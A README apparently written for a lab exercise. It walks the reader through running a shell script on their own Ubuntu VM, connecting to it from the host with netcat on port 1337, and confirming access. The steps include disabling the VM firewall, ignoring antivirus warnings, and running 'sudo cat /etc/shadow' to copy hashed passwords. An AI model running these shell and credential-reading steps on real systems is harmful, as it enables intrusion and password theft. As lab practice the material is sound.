# How to use this exploit

> [!IMPORTANT]
>
> These instruction may not be used against any real life target under _ANY_ circumstances.
>
> The author does not provide warranty of **ANY KIND**, read the [LICENSE](./UNLICENSE).

## Setting up the environment

> Note: This exploit is only effective against a _Linux_ target, Windows targets may not be as easy to exploit.

1. Get a good defense lawer.

2. Download a Ubuntu virtual machine from [Canonical](https://ubuntu.com/download/desktop), or
   use a cyberpartiot **linux** VM already provided.

3. Set your vm to **NAT** or **Host Only**, DO NOT set it to bridged mode. Instructions on how to do this can be found online. NAT is usually already the default, so you can usually skip this step.

4. Verify that python is installed:
  ```bash
  python3 --version
  ```
  If this command fails, you will need to install python.

5. Download the script on your **virtual machine**. Ignore any warnings from antivirus software.
6. Disable WIFI on your host so you don't get arrested.
7. Obtain your guest VM ip.

```bash
ip addr
# Ip address should be in your output
```

The ip address should be in the form of `192.168.x.x`, look carefully. 
8. Disable firewall on your VM.

```bash
sudo ufw disable
```

## Executing the exploit

1. Run the script on your VM.

```bash
cd Downloads
sudo chmod u+x reverse_shell.py
sudo python3 reverse_shell.py
```

You should see a blank line with no output, this is normal, keep this terminal up, you will
need it later.

2. (Optional) Start Wireshark on your host to moniter network traffic.
   Open Wireshark, if it's installed; then, set the capture network to `VMware Network Adapter VMnet 8`,
   leave the window up.

3. On your host, if you have netcat installed, run

```powershell
# Replace <IP_ADDRESS> with your actual VM ip address
nc.exe <IP_ADDRESS> 1337
```

Otherwise, a simple crude, script is provided, make sure to update the ip addresses in the [script](./exploit.ps1)
as well.

```powershell
.\exploit.ps1
```

4. Confirm exploit shell in powershell, make sure to type slowly, and not make any mistakes, you do not have an actual
   terminal emulator:

```bash
# Confirm shell access
whoami
# Leave a message
echo "I was here" > test.txt
# Copy hashed passwords
sudo cat /etc/shadow
```

5. Save and inspect the captured traffic in Wireshark.

## Cleaning up

1. Clean up by killing both processes with CTRL+C, restart or shutdown guest to be safe.
2. Prepare your defense with your lawer.
